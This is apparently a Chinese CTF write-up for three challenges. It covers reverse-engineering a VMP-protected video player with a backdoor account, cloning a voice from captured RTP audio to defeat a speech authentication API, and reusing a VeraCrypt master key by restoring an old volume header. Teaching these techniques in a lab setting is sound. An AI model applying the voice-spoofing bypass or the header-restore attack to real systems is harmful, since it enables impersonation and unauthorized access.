IDA加载Dump的程序，可以通过字符串定位到Login页面代码，但是会发现Login按钮后调用的相关登入Check函数，被VMP虚拟保护了，所以无法正向从这边分析。

题目说存在后门账户，猜测会通过strcmp判断用户名或密码文本（这边通过断点用户名或密码的内存进行后续分析也可以）

随便输入用户名和密码后，断点strcmp，点击Login按钮断下，发现会判断一次用户名是否为 WMAdmin_#6&JZZ%B ，证实确实存在后门用户名判断，但是目前还是登入失败。

字符串这边可以看到一些系统信息相关字符串。

定位到字符串相关调用函数，再查函数的交叉调用，发现这边会调用多个引用到系统字符串相关函数。

dbg定位到调用这些函数的主函数，断点，发现正常输入随机用户名和密码并不会触发，用户名输入后门用户名时会触发。

这个获取系统信息的函数会断下，执行到ret，发现是获取了多个系统信息字串，然后拼接到一起返回。

单步返回到这边，分析这部分代码，发现是将获取到的系统信息字串进行MD5，然后逐字节push_back到一个vector容器中。

执行到push_back之后的Call，让所有数据添加完毕，push_back的第一个参数rcx就是容器对象本身，也就是 [rsp+80] ，对 [rsp+80] 下8字节的硬件断点，运行，会断到下面这个函数。

单步运行到返回，来到如下函数，复制部分二进制 48 63 44 24 24 48 89 44 24 50 48 8B 8C 24 D0 00 00 00 E8 E9 92 FF FF ，到IDA搜索字节找到对应函数进行反编译分析。

可以发现这边是将刚刚系统信息MD5的Vector数据传入进来然后逐个与v5数组比对，如果相等则返回1，不等则返回0。

结合题目信息，可以知道该软件登入后门用户的时候还会对机器进行校验，如果是指定机器才会登入成功。

尝试运行到ret，将函数返回值rax修改成1。

结果动调发现上面MD5数组在后续仍被访问，最后会到这边，v34就是上面的那个数组对象，第一个箭头函数是判断数组是否为空，如果为空则报错账号密码错误，如果不为空则把数据复制给a1参数的Vector数组。

Vector判断是否数据为空：

这边就可以该程序登入的大概流程：

输入账号、密码

输入账号、密码

判断是否为后门账户名

判断是否为后门账户名

获取机器信息MD5，储存到Vector数组

获取机器信息MD5，储存到Vector数组

返回Vector数组，如果账号密码错误则Vector数组为空，如果后门账号登入失败也同样为空。

返回Vector数组，如果账号密码错误则Vector数组为空，如果后门账号登入失败也同样为空。

将返回的MD5信息数组数据复制到登入函数的参数Vector容器中。

将返回的MD5信息数组数据复制到登入函数的参数Vector容器中。

上面操作流程中我们将检验机器的那个函数返回值改成了1，也就是true，让他通过后门登入，所以返回了MD5数据数组。

IDA字符串可以找到"Open File"和"Play Video"相关字串，跳转到调用函数，就可以看到这个是登入后的页面相关函数。

"Open File"下面那个Call就是初始化结构，打开对话框的。

通过调试该页面函数，发现第一个箭头就是将对话框里面选中的文件目录绘制到窗口上，上面的(255,255,255,255)就是字体颜色，第二个箭头处判断选中文件目录是否为空，如果不为空则返回1，为空则弹对话框要求选中一个.mp0后缀的文件并返回0。

通过相关字符串查交叉引用定位到Player Page页面，这边也能看到打开视频文件的错误信息，复制函数部分代码字节 48 89 54 24 10 48 89 4C 24 08 56 57 48 81 EC B8 01 00 00 B8 04 00 00 00 ，到dbg搜索，对函数头下硬件断点。

选择video.mp0文件，然后点击Play按钮断下，发现该函数的参数一rcx是上面返回的MD5 Vector数据对象，进入两层就可以看到之前得到的MD5数据。

IDA这边可以看到判断是否通过a2文件路径的读入文件成功，然后传入文件数据以及a1参数（MD5数据）调用了一个函数，动调可以发现这边第三个参数就是返回的数据，那么这边就可以猜测就是视频数据解密函数。

通过题目可以知道该视频播放器并没有开发完成，在下面也看不到对该返回数据操作的相关代码，以及播放视频相关代码，所以就只能断在上面函数调用，单步执行，然后拿到第三个参数的数据，手动导出到文件。

题目可知该视频是由后门账户加密的，且解密的时候有传入系统信息MD5数据，所以要在MD5函数调用处将数据修改成上面校验的目标数据，也就是后门账号电脑系统信息MD5数据。

这样后续解密的时候就会传入后门账号电脑系统信息MD5数据，成功解密由后门账号加密的视频。

断在该处记下参数三r8的地址，单步执行后，跳转到r8地址，将md5数据修改成 B4 EC ED FE 29 6E DE 7B 93 84 57 AF 61 9C 83 4B 。

复制IDA中的调用解密函数的汇编字节 4C 8D 05 C1 9D 02 00 48 8B 94 24 D0 01 00 00 48 8D 0D 92 9D 02 00 E8 7D 35 F9 FF ，dbg搜索定位到解密函数调用，断下。

选择video.mp0文件，点击Play按钮断下，记下参数三r8地址，单步执行Call，然后等待解密完成，跳转到r8地址。

可以看到r8这边还是一个Vector结构，第一个是数据头指针，第二个是数据尾指针，相减就是数据大小，这边计算得到为 11904 字节大小。

进入第一个地址，就可以看到成功解密出来的相关mp4文件数据。

使用Scylla插件，File->Dump memory，填入数据头指针地址，以及数据大小，进行Dump。

Dump得到mp4文件，打开就可以看到输入Flag的视频，拉到最后就是完整Flag。

## Misc

### Shopping company & phishing email

指路出题人博客 https://www.snowywar.top/4622.html

### Voice_hacker

打开题目链接。是一个音频认证系统，要求说出CTF，启动通过认证来获取flag：

通过抓包可以发现会发送一个音频出去，那个认证接口需要先记住：

然后打开提供的流量文件，发现是一堆udp的数据：

流量头特征和接收的端口可以知道这是个RTP的流量，这个流量一般由于电话协议，这里我们decode as把udp流量选择为RTP

然后电话中RTP流拿到音频

将音频提取后交给[GPT-SoVITS]( RVC-Boss/GPT-SoVITS: 1 min voice data can also be used to train a good TTS model! (few shot voice cloning) )（不唯一，其他的AItts也可）处理音频，训练音频等（详细步骤可以看GPT-SoVITS的操作文档）

最后输出“C T F，启动！”生成伪造音频即可，然后这里用上前面的接口，直接发送wav过去：

```
import requests

url = "http://url/api/authenticate"

wav_path = r"audio.wav"

headers = {
 "Accept-Language": "zh-CN,zh;q=0.9",
 "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36",
 "Accept": "*/*",
 "Origin": "http://url",
 "Referer": "http://url/",
 "Accept-Encoding": "gzip, deflate, br",
 "Connection": "keep-alive"
}

files = {
 "audio": ("recording.wav", open(wav_path, "rb"), "audio/wav")
}

response = requests.post(url, headers=headers, files=files)

print("Status Code:", response.status_code)
print("Response Text:", response.text)
```

就可以得到flag

### GitHacker

这里直接使用 git log 命令是拉不全log日志的，做了部分回滚的操作

git reflog 可以看到完整的日志

简单分析一下，主要是做了

```
1.上传一个加密文件
2.设置密码
3.改变密码
4.重新上传文件
5.回滚
```

先自由发挥把 password 和两个 加密文件 image.jpg、image.png拿到，我这里是用 git checkout

分析一下 image.png ，乱七八糟的数据

加上十分规整的文件大小

根据经验就可以猜出来加密方式是 vc容器

很多选手反应这个加密方式不清楚，个人出题时感觉这偏常识性知识点就并没有在题目里多给线索 现在想想也许把 commit 换成 encryptedContainer 会更好，但也稍微过于明显

很多选手反应这个加密方式不清楚，个人出题时感觉这偏常识性知识点就并没有在题目里多给线索

现在想想也许把 commit 换成 encryptedContainer 会更好，但也稍微过于明显

直接使用之前获取的密码 EasyP@ssw0rd_from_Git_History 挂载加密容器 image.png ，得到 flag1

然后根据提示及结合 log 可以猜测， flag2 应该就在 image.jpg 里了

但是密码被修改过直接同样密码挂载肯定失败

但通过日志描述，加上一点实际操作可以猜测，出题人在修改密码的时候是直接修改了vc加密卷密码（事实上现实里大部分也都是这么操作的）

这样子修改密码会导致vc的密码复用（称不上漏洞，更像是安全问题）

通过对比两个容器的文件内容也可以印证这一点。除了容器卷头的部分数据被改变了，后面绝大多数的内容并没有变化

而导致密码复用的前提要先理解vc的卷加密原理

vc在一开始创建加密卷的时候会设定一个主密钥 Masterkey ，这个是由最开始的随机数（鼠标随便乱移的熵）生成的，用于对数据区进行加解密。之后由用户设定 挂载密码 ，是用于加解密主密钥 Masterkey 的。

因此在用户更改vc的 挂载密码 时候其实并没有更改 Masterkey ，只是更改了 Masterkey 的解密密码。

这主要是方便于对于几个GB甚至更大的vc容器快速修改 挂载密码 。

这主要是方便于对于几个GB甚至更大的vc容器快速修改 挂载密码 。

基于以上，由于 image.jpg 仅仅是在 image.png 的基础上修改了 挂载密码 ，并没有修改 masterkey ，因此直接备份 image.png 的 加密卷头 （包含了使用image.png挂载密码加密后的主密钥），恢复到 image.jpg 上，即可用 image.png 的挂载密码，即 EasyP@ssw0rd_from_Git_History ，解开 image.jpg ，拿到第二段flag
